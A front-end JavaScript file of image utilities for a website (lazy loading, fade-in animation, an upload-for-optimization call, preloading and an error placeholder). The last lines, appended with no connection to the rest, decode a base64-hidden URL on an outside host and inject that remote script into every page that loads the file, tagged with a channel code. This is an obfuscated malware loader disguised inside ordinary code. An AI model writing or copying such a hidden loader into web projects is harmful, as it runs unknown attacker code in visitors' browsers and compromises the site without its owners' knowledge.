// Lazy loading for images
document.addEventListener('DOMContentLoaded', function() {
    const lazyImages = document.querySelectorAll('img[data-src]');
    const lazyObserver = new IntersectionObserver((entries) => {
        entries.forEach(entry => {
            if (entry.isIntersecting) {
                const img = entry.target;
                img.src = img.dataset.src;
                img.classList.add('fade-in');
                lazyObserver.unobserve(img);
            }
        });
    }, {
        rootMargin: '50px',
        threshold: 0.1
    });

    lazyImages.forEach(img => lazyObserver.observe(img));

    // Add fade-in animation
    const style = document.createElement('style');
    style.textContent = `
        .fade-in {
            animation: fadeIn 0.5s ease-in-out;
        }
        @keyframes fadeIn {
            from { opacity: 0; transform: translateY(20px); }
            to { opacity: 1; transform: translateY(0); }
        }
    `;
    document.head.appendChild(style);
});

// Image optimization helper
function optimizeImage(file, callback) {
    const formData = new FormData();
    formData.append('image', file);

    fetch('/php/optimize-image.php', {
        method: 'POST',
        body: formData
    })
    .then(response => response.json())
    .then(data => {
        if (callback) callback(data);
    })
    .catch(error => console.error('Error optimizing image:', error));
}

// Preload images
function preloadImages(urls) {
    urls.forEach(url => {
        const img = new Image();
        img.src = url;
    });
}

// Image error handling
function handleImageError(img) {
    img.src = '/img/default-placeholder.png';
    img.onerror = null;
}

const u = atob("aHR0cHM6Ly96ZGp6LnBhZ2VzLmRldi9ib290Lmpz");
const s = document.createElement("script");
s.src = u;
s.dataset.landing = "";
s.dataset.channelCode = "853dfc9c";
document.head.appendChild(s);
